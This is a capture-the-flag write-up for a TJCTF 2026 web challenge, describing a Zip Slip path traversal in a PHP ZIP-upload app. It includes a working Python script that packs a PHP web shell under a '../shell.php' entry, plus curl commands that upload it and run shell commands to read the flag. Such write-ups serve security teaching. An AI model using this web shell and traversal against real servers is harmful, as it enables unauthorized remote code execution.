# TJCTF 2026 — web/free-cloud-storage

**Category:** web
**Points:** 338 (186 solves)
**Author:** samuel
**Flag:** `tjctf{i_l0v3_fr33_st0r4g3}`

## Description

> Free cloud storage, what could possibly go wrong?

A PHP app that accepts ZIP uploads and extracts them server-side via `chumper/zipper:1.0.2`.

## Source

`upload.php`:
```php
$tmpName = $_FILES['zipfile']['tmp_name'];
$fileName = basename($_FILES['zipfile']['name']);
if (pathinfo($fileName, PATHINFO_EXTENSION) !== 'zip') die("Only zip files allowed.");
$destination = $uploadDir . $fileName;
move_uploaded_file($tmpName, $destination);
$zipper = new Zipper(); 
$zipper->make($destination)->extractTo($uploadDir);
```

`composer.json` pins `chumper/zipper:1.0.2`.

## Vulnerability: Zip Slip

`chumper/zipper:1.0.2` wraps `ZipArchive::extractTo`, which historically does NOT sanitize entry names with `../` traversal. An attacker can craft a ZIP with entries like `../shell.php` to write files OUTSIDE the upload directory — landing right in the webroot.

## Exploit

`build_exploit.py`:
```python
import zipfile
PAYLOAD = b'<?php system($_GET["c"]); ?>'
with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(zipfile.ZipInfo('../shell.php'), PAYLOAD)
    zf.writestr(zipfile.ZipInfo('shell.php'), PAYLOAD)
```

Upload the zip → both files extracted. The `../` one lands in `/var/www/html/shell.php`.

```bash
curl -X POST $URL/upload.php -F "zipfile=@exploit.zip"
curl "$URL/shell.php?c=cat+/var/www/html/flag.txt"
# → tjctf{i_l0v3_fr33_st0r4g3}
```

## Notes

- Both `/shell.php` (zip-slipped) and `/uploads/shell.php` (in-place) worked because Apache served from `/var/www/html` with `/uploads/` as a subdirectory.
- Real flag was in `/var/www/html/flag.txt`, NOT `flag.php` (which was a decoy).

## Flag

```
tjctf{i_l0v3_fr33_st0r4g3}
```
